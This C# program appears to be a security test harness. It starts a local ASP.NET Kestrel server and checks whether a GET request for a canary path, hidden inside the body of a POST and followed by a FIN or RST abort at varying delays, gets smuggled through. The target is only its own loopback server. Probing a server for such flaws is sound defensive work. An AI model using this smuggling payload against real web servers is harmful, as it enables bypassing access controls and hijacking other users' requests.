using System.Net;
using System.Net.Sockets;
using System.Text;

string logPath = "/tmp/l52-requests.log";
File.WriteAllText(logPath, "L52_START\n");
static void Log(string s) { try { File.AppendAllText("/tmp/l52-requests.log", s + "\n"); } catch { } }

var builder = WebApplication.CreateBuilder(args);
builder.Logging.SetMinimumLevel(LogLevel.Error);
builder.WebHost.ConfigureKestrel(o => o.Listen(IPAddress.Loopback, 5595));
var app = builder.Build();

app.Use(async (ctx, next) =>
{
    Log($"DISPATCH path={ctx.Request.Path} conn={ctx.Connection.Id} method={ctx.Request.Method}");
    await next();
});
// Handler intentionally does NOT read the body.
app.MapPost("/ok", () => "OK");
app.MapGet("/smuggled-canary", () => { Log("SMUGGLED_CANARY_DISPATCHED"); return "CANARY"; });
app.MapGet("/health", () => "HEALTH");

await app.StartAsync();
Console.WriteLine("L52_SERVER_STARTED 127.0.0.1:5595");
File.AppendAllText(logPath, "SERVER_STARTED\n");

string smuggle = "GET /smuggled-canary HTTP/1.1\r\nHost: x\r\n\r\n";
var delays = new[] { 0, 1, 2, 3, 5, 8, 12, 20, 30 };
int canaryCount = 0;

void RunOne(string mode, int delayMs, int iter)
{
    try
    {
        using var tcp = new TcpClient();
        tcp.Connect(IPAddress.Loopback, 5595);
        var ns = tcp.GetStream();
        var head = Encoding.ASCII.GetBytes("POST /ok HTTP/1.1\r\nHost: x\r\nContent-Length: 500\r\nConnection: keep-alive\r\n\r\n");
        var bodyPrefix = Encoding.ASCII.GetBytes(smuggle);
        ns.Write(head, 0, head.Length);
        ns.Write(bodyPrefix, 0, bodyPrefix.Length);
        ns.Flush();
        if (delayMs > 0) Thread.Sleep(delayMs);
        if (mode == "rst")
        {
            tcp.LingerState = new LingerOption(true, 0);
        }
        tcp.Close();
    }
    catch (Exception e) { Log($"CLIENT_EX mode={mode} delay={delayMs} iter={iter} {e.GetType().Name}"); }
}

// Control 1: no abort, complete a valid request then a second valid request (pipelined sanity).
try
{
    using var tcp = new TcpClient(); tcp.Connect(IPAddress.Loopback, 5595);
    var ns = tcp.GetStream();
    var b = Encoding.ASCII.GetBytes("GET /health HTTP/1.1\r\nHost: x\r\nConnection: keep-alive\r\n\r\nGET /ok HTTP/1.1\r\nHost: x\r\nContent-Length: 0\r\nConnection: close\r\n\r\n");
    ns.Write(b, 0, b.Length); ns.Flush();
    Thread.Sleep(500);
    tcp.Close();
}
catch (Exception e) { Log("CONTROL_PIPE_EX " + e.GetType().Name); }

// Control 2: same CL/body bytes but keep the connection open, then send the rest of the 500-byte body (no abort).
try
{
    using var tcp = new TcpClient(); tcp.Connect(IPAddress.Loopback, 5595);
    var ns = tcp.GetStream();
    var head = Encoding.ASCII.GetBytes("POST /ok HTTP/1.1\r\nHost: x\r\nContent-Length: 500\r\nConnection: close\r\n\r\n");
    var body = Encoding.ASCII.GetBytes(smuggle);
    var pad = new byte[500 - body.Length];
    ns.Write(head, 0, head.Length); ns.Write(body, 0, body.Length); ns.Write(pad, 0, pad.Length); ns.Flush();
    Thread.Sleep(500);
    tcp.Close();
}
catch (Exception e) { Log("CONTROL_FULLBODY_EX " + e.GetType().Name); }

int iterCount = 0;
foreach (var mode in new[] { "fin", "rst" })
{
    foreach (var d in delays)
    {
        for (int i = 0; i < 20; i++)
        {
            iterCount++;
            RunOne(mode, d, i);
            Thread.Sleep(5);
        }
    }
}

Thread.Sleep(1000);
var text = File.ReadAllText(logPath);
canaryCount = text.Split('\n').Count(l => l.Contains("SMUGGLED_CANARY_DISPATCHED"));
var dispatch = text.Split('\n').Count(l => l.StartsWith("DISPATCH "));
Console.WriteLine($"L52_RESULT iterations={iterCount} dispatches={dispatch} smuggled_canary={canaryCount}");
Console.WriteLine("L52_DISPATCH_LINES:");
foreach (var l in text.Split('\n').Where(l => l.StartsWith("DISPATCH ") || l.Contains("SMUGGLED")).Take(60)) Console.WriteLine(l);
await app.StopAsync();
Console.WriteLine("DONE");
